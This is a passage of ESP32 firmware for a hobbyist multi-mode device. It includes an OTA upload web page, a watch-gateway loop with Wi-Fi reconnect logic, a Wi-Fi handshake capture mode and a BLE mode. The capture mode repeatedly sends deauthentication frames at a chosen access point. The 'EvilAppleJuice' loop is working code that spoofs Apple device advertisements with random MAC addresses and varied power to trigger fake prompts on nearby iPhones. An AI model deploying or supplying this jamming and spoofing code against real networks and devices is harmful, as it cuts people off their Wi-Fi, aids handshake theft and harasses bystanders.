    var html='芯片：'+esc(d.chipModel)+' ('+d.chipCores+'核)<br>'+
    'Flash大小：'+d.flashSize+' bytes<br>'+
    'Flash模式：'+d.flashMode+'<br>'+
    '可用内存：'+d.freeHeap+' bytes<br>';
    if(d.rollbackEnabled){
      html+='<span style="color:#27ae60">✅ 回滚保护已启用</span><br>';
    }
    if(d.runningPartition){
      html+='运行分区：'+esc(d.runningPartition)+' (0x'+d.runningAddr.toString(16)+', '+(d.runningSize/1024/1024).toFixed(1)+'MB)<br>';
    }
    if(d.nextPartition){
      html+='下次写入：'+esc(d.nextPartition)+' (0x'+d.nextAddr.toString(16)+', '+(d.nextSize/1024/1024).toFixed(1)+'MB)<br>';
    }
    document.getElementById('deviceInfo').innerHTML=html;
  }
}

async function uploadFile(n){
  var fileInput=document.getElementById('file'+n);
  var addrInput=document.getElementById('addr'+n);
  if(!fileInput.files[0]){alert('请选择文件');return}
  var addr=addrInput.value.trim()||'0x10000';
  var file=fileInput.files[0];
  document.getElementById('uploadResult').textContent='正在上传 '+file.name+' 到 '+addr+' ...';
  document.getElementById('ledIndicator').className='led-indicator led-blink';
  document.getElementById('ledText').textContent='升级中...';

  var formData=new FormData();
  formData.append('file',file);
  formData.append('addr',addr);

  try{
    let r=await fetch('/ota/upload?addr='+encodeURIComponent(addr),{method:'POST',body:formData});
    let t=await r.text();
    try{let d=JSON.parse(t);
      if(d.ok){
        document.getElementById('uploadResult').innerHTML='✅ '+file.name+' 上传成功<br>地址：0x'+addr.toString(16)+'<br>大小：'+file.size+' bytes';
        document.getElementById('ledIndicator').className='led-indicator led-on';
        document.getElementById('ledText').textContent='升级完成，2秒后重启...';
        document.getElementById('otaStatus').textContent='升级完成！LED常亮2秒后设备将自动重启。';
        setTimeout(function(){document.body.innerHTML='<div style="text-align:center;padding:40px"><h2>✅ 升级完成</h2><p>设备正在重启，请等待约15秒后重新连接WiFi热点</p></div>'},2000);
      }else{
        document.getElementById('uploadResult').innerHTML='❌ 上传失败：'+esc(d.error||'未知错误');
        document.getElementById('ledIndicator').className='led-indicator';
        document.getElementById('ledText').textContent='失败';
      }
    }catch(e){
      document.getElementById('uploadResult').innerHTML='❌ 响应解析失败：'+esc(t.substring(0,200));
      document.getElementById('ledIndicator').className='led-indicator';
      document.getElementById('ledText').textContent='失败';
    }
  }catch(e){
    document.getElementById('uploadResult').innerHTML='❌ 上传错误：'+esc(String(e));
    document.getElementById('ledIndicator').className='led-indicator';
    document.getElementById('ledText').textContent='失败';
  }
}

function switchProj(t){
  var names={1:'项目1（手表网关）',2:'项目2（BLE广播）',3:'项目3（WiFi抓包）',4:'项目4（手环上网-废弃）',5:'项目5（网络测速）',6:'空中升级'};
  if(!confirm('确定切换到'+names[t]+'吗？设备将重启。'))return;
  api('/setup/project/switch?target='+t,{method:'POST'}).then(d=>{if(d.ok)document.body.innerHTML='<div style="text-align:center;padding:40px"><h2>🔄 正在切换...</h2><p>设备重启中，请等待约15秒后重新连接WiFi热点</p></div>';else alert('切换失败:'+(d.error||''))});
}

loadDeviceInfo();
</script>
</body></html>
)HTMLOTA";


// 项目3主循环
void wifiCaptureLoop() {
  static unsigned long lastCheck = 0;
  
  // 处理HTTP请求
  if (gServerStarted) server.handleClient();
  
  // WiFi连接超时检查（非抓包模式下的手动连接）
  if (gConnectInProgress && !gCaptureRunning) {
    if (millis() - gConnectStartMs >= 15000) {
      Serial.println("WIFI_CONNECT_TIMEOUT");
      gConnectInProgress = false;
      if (!gWifiConnected) {
        gConnectError = "连接超时";
      }
    }
  }
  
  // 检查抓取超时（UINT32_MAX表示永不停止）
  if (gCaptureRunning && gCaptureTimeoutSec != 0xFFFFFFFF && millis() - gCaptureStartMs >= gCaptureTimeoutSec * 1000) {
    Serial.println("CAPTURE_TIMEOUT");
    stopCapture();
  }
  
  // Deauth周期性发送（每秒10帧）
  if (gDeauthRunning && millis() - gDeauthLastSendMs >= 100) {
    gDeauthLastSendMs = millis();
    sendDeauthFrame(gDeauthBssid, gDeauthChannel);
  }
  
  // LED指示：抓取中快闪，空闲慢闪
  static unsigned long ledLast = 0;
  static bool ledState = false;
  if (gCaptureRunning) {
    if (millis() - ledLast >= 100) {
      ledLast = millis();
      ledState = !ledState;
      digitalWrite(kHeartbeatLedPin, ledState ? HIGH : LOW);
    }
  } else {
    if (millis() - ledLast >= 2000) {
      ledLast = millis();
      ledState = !ledState;
      digitalWrite(kHeartbeatLedPin, ledState ? HIGH : LOW);
    }
  }
  
  // BOOT键15秒重置（项目3专用）
  if (digitalRead(kSetupTriggerPin) == LOW) {
    unsigned long btnStart = millis();
    while (digitalRead(kSetupTriggerPin) == LOW) {
      if (gServerStarted) server.handleClient();
      unsigned long held = millis() - btnStart;
      // 15秒
      if (held >= 15000) {
        Serial.println("PROJECT3_BOOT_15S_RESET to project1");
        prefs.putInt("project", 1);
        prefs.putBool("project2", false);
        gRestartRequested = true;
        if (gCaptureRunning) stopCapture();
        return;
      }
      delay(10);
    }
  }
  
  // 检查重启标志
  if (gRestartRequested) {
    delay(300);
    ESP.restart();
  }
  
  delay(2);
}

// EvilAppleJuice BLE广播循环（项目2模式）
// 基于原始 EvilAppleJuice-ESP32 代码，适配 ESP32-WROOM-32
// 5秒周期：1秒广播 + 4秒间隔，期间持续处理HTTP/LED/按键
void evilAppleLoop() {
  // BLE未就绪：只处理HTTP，不广播
  if (!gProject2BleReady || !pAdvertising) {
    if (gServerStarted) server.handleClient();
    delay(100);
    return;
  }

  // 检查重启标志
  if (gRestartRequested) {
    Serial.println("PROJECT2_RESTART from evilAppleLoop");
    delay(300);
    ESP.restart();
  }

  // 处理HTTP请求
  if (gServerStarted) server.handleClient();

  // === 生成新一轮广播数据 ===
  // 1. 生成随机MAC地址
  esp_bd_addr_t dummy_addr = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
  for (int i = 0; i < 6; i++) {
    dummy_addr[i] = random(256);
    if (i == 0) {
      dummy_addr[i] |= 0xF0;  // 前4位需要为高
    }
  }

  // 2. 随机选择一个Apple设备进行广播
  int idx = random(0, sizeof(ALL_DEVICES) / sizeof(ALL_DEVICES[0]));
  AppleDevice dev = ALL_DEVICES[idx];

  uint8_t packet[31];
  size_t packetLen;
  generatePacket(dev, packet, packetLen);

  Serial.printf("BLE_ADV dev=%s len=%d\n", dev.name, (int)packetLen);

  // 3. 构建广播数据
  BLEAdvertisementData oAdvertisementData;
  oAdvertisementData.addData(std::string((char*)packet, packetLen));

  // 4. 随机选择广播PDU类型
  int adv_type = random(3);
  if (adv_type == 0) {
    pAdvertising->setAdvertisementType(ADV_TYPE_IND);
  } else if (adv_type == 1) {
    pAdvertising->setAdvertisementType(ADV_TYPE_SCAN_IND);
  } else {
    pAdvertising->setAdvertisementType(ADV_TYPE_NONCONN_IND);
  }

  // 5. 设置随机设备地址和广播数据
  pAdvertising->setDeviceAddress(dummy_addr, BLE_ADDR_TYPE_RANDOM);
  pAdvertising->setAdvertisementData(oAdvertisementData);

  // 6. 随机信号强度
  int rand_val = random(100);
  if (rand_val < 70) {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
  } else if (rand_val < 85) {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P7);
  } else if (rand_val < 95) {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P6);
  } else {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P3);
  }

  // 7. 开始广播
  pAdvertising->start();

  // 8. 广播持续1秒（非阻塞，期间处理HTTP/LED/按键）
  unsigned long broadcastStart = millis();
  while (millis() - broadcastStart < 1000) {
    if (gServerStarted) server.handleClient();
    serviceHeartbeatLed();

    // 检查BOOT键
    if (digitalRead(kSetupTriggerPin) == LOW) {
      unsigned long btnStart = millis();
      while (digitalRead(kSetupTriggerPin) == LOW) {
        delay(10);
      }
      unsigned long pressDur = millis() - btnStart;
      if (pressDur >= kSetupTriggerHoldMs) {
        Serial.println("PROJECT2_BOOT_LONG_PRESS switch to project1");
        prefs.putBool("project2", false);
        gRestartRequested = true;
        pAdvertising->stop();
        return;
      }
    }

    if (gRestartRequested) {
      pAdvertising->stop();
      delay(300);
      ESP.restart();
    }
    delay(20);
  }

  // 9. 停止广播
  pAdvertising->stop();

  // 10. 间隔4秒（总周期5秒），非阻塞等待
  unsigned long waitStart = millis();
  while (millis() - waitStart < 4000) {
    if (gServerStarted) server.handleClient();
    serviceHeartbeatLed();

    // 检查BOOT键
    if (digitalRead(kSetupTriggerPin) == LOW) {
      unsigned long btnStart = millis();
      while (digitalRead(kSetupTriggerPin) == LOW) {
        delay(10);
      }
      unsigned long pressDur = millis() - btnStart;
      if (pressDur >= kSetupTriggerHoldMs) {
        Serial.println("PROJECT2_BOOT_LONG_PRESS switch to project1");
        prefs.putBool("project2", false);
        gRestartRequested = true;
        return;
      }
    }

    if (gRestartRequested) {
      delay(300);
      ESP.restart();
    }
    delay(20);
  }
}

void loop() {
  // 检查重启标志（项目1和项目2通用）
  if (gRestartRequested) {
    Serial.println("GLOBAL_RESTART from loop");
    delay(300);
    ESP.restart();
  }

  // 项目4模式：小米手环上网桥接
  if (gProject4Mode) {
    p4Loop();
    return;
  }

  // 项目5模式：网络测速
  if (gProject5Mode) {
    if (gServerStarted) server.handleClient();
    serviceHeartbeatLed();
    delay(2);
    return;
  }

  // 空中升级模式
  if (gOtaMode) {
    if (gServerStarted) server.handleClient();
    serviceHeartbeatLed();
    delay(2);
    return;
  }

  // 项目3模式：WiFi握手包抓取
  if (gProject3Mode) {
    wifiCaptureLoop();
    return;
  }

  // 项目2模式：运行EvilAppleJuice BLE广播
  if (gProject2Mode) {
    evilAppleLoop();
    return;
  }

  // 项目1模式：原始手表网关逻辑
  handleWatchProbeSerial();

  // Normal configured boot defers OLED allocation until Wi-Fi is actually up,
  // so the Bluetooth controller and esp_wifi_init see an unfragmented heap.
  if (!gDisplayReady && gDisplayInitDeferred && WiFi.status() == WL_CONNECTED) {
    gDisplayInitDeferred = false;
    initDisplay();
  }

  // OLED 状态屏：节流刷新，覆盖配网/正常两种模式（配网分支会提前 return）。
  if (gDisplayReady && static_cast<int32_t>(millis() - gLastDisplayMs) >=
                           static_cast<int32_t>(kDisplayRefreshMs)) {
    gLastDisplayMs = millis();
    renderDisplay();
  }

  // 心跳 LED：必须在配网分支 return 之前调用，否则配网模式下灯不闪。
  serviceHeartbeatLed();

  // 配网模式：仅服务 AP 上的 HTTP 配置页面，不做桥接/重连。
  if (gSetupMode) {
    if (gServerStarted) server.handleClient();
    delay(2);
    return;
  }

  // 正常工作模式：启动 HTTP 服务器（STA 连接后）。
  if (!gServerStarted && WiFi.status() == WL_CONNECTED) {
    server.begin();
    gServerStarted = true;
    Serial.println("HOSHINO_HTTP_SERVER_STARTED");
  }
  if (gServerStarted) server.handleClient();
  maintainMdns();

  // BOOT 长按触发配网已由独立任务 setupTriggerTask 处理（不依赖本循环）。

  // 自动重连与可选的 10 分钟无连接恢复出厂逻辑
  if (gBootMs == 0) gBootMs = millis();
  const uint32_t now = millis();
  const bool wifiConnected = (WiFi.status() == WL_CONNECTED);

  // 只要 WiFi 或手表桥接任一处于已连接状态，持续刷新最近成功时间并重置退避
  if (wifiConnected) {
    gWifiReconnectFailCount = 0;
    gLastWifiReconnectAttemptMs = 0;
  }
  if (wifiConnected || gWatchConnected) {
    gEverConnected = true;
    gLastSuccessMs = now;
  }

  // 可选：10 分钟无连接自动恢复出厂（默认关闭，且仅在未手动暂停重连时检查）
  if (autoFactoryResetEnabled && !gWatchAutoReconnectSuppressed) {
    const bool neverConnectedTimeout =
        !gEverConnected && static_cast<uint32_t>(now - gBootMs) >= kFactoryResetTimeoutMs;
    const bool lostConnectionTimeout =
        gEverConnected && gLastSuccessMs > 0 &&
        static_cast<uint32_t>(now - gLastSuccessMs) >= kFactoryResetTimeoutMs;
    if (neverConnectedTimeout || lostConnectionTimeout) {
      Serial.println(neverConnectedTimeout
                         ? "FACTORY_RESET_REASON 10min_no_connection"
                         : "FACTORY_RESET_REASON 10min_since_last_connection");
      prefs.putBool("force_setup", true);
      prefs.remove("ssid");
      prefs.remove("wifi_pass");
      prefs.remove("watch_mac");
      prefs.remove("watch_auth");
      prefs.remove("watch_auto");
      prefs.putInt("project", 1);
      prefs.putBool("project2", false);
      delay(300);
      ESP.restart();
    }
  }

  // 阶梯退避自动重连：3s → 5s → 10s → 30s → 60s（并保持 60s）
  if (!gWatchAutoReconnectSuppressed && !gWatchBridgeRunning && !gWatchBridgeTask) {
    bool startedWatchNow = false;

    // 1. 尝试重连手表（与 WiFi 计时器独立，避免互相抢占冷却时间）
    const uint32_t watchDelayMs = getReconnectBackoffMs(gWatchReconnectFailCount);
    const bool watchCanAttempt =
        gLastWatchReconnectAttemptMs == 0 ||
        static_cast<uint32_t>(now - gLastWatchReconnectAttemptMs) >= watchDelayMs;
    if (watchMac.length() == 17 && watchAuthKey.length() == 32 &&
        static_cast<uint32_t>(now - gBootMs) >= kReconnectStartDelayMs &&
        watchCanAttempt) {
      Serial.printf("WATCH_RECONNECT attempt fail=%lu delay=%lu\n",
                    static_cast<unsigned long>(gWatchReconnectFailCount),
                    static_cast<unsigned long>(watchDelayMs));
      String error;
      if (startWatchBridge(error)) {
        startedWatchNow = true;
      } else if (error != "already_running") {
        Serial.printf("WATCH_RECONNECT_FAILED reason=%s\n", error.c_str());
        gLastWatchReconnectAttemptMs = now;
        if (gWatchReconnectFailCount < kReconnectBackoffCount) {
          gWatchReconnectFailCount++;
        }
      }
    }

    // 2. 尝试重连 WiFi（避免与刚启动的 BT 控制器同拍争抢堆内存）
    const uint32_t wifiDelayMs = getReconnectBackoffMs(gWifiReconnectFailCount);
    const bool wifiCanAttempt =
        gLastWifiReconnectAttemptMs == 0 ||
        static_cast<uint32_t>(now - gLastWifiReconnectAttemptMs) >= wifiDelayMs;
    if (!startedWatchNow && !wifiConnected && !ssid.isEmpty() && wifiCanAttempt) {
      Serial.printf("WIFI_RECONNECT attempt fail=%lu delay=%lu at=%lu\n",
                    static_cast<unsigned long>(gWifiReconnectFailCount),
                    static_cast<unsigned long>(wifiDelayMs),
                    static_cast<unsigned long>(now));
      WiFi.disconnect(false, false);
      WiFi.mode(WIFI_STA);
      WiFi.begin(ssid.c_str(), wifiPass.c_str());
      gLastWifiReconnectAttemptMs = now;
      if (gWifiReconnectFailCount < kReconnectBackoffCount) {
        gWifiReconnectFailCount++;
      }
    }
  }
  delay(2);
}
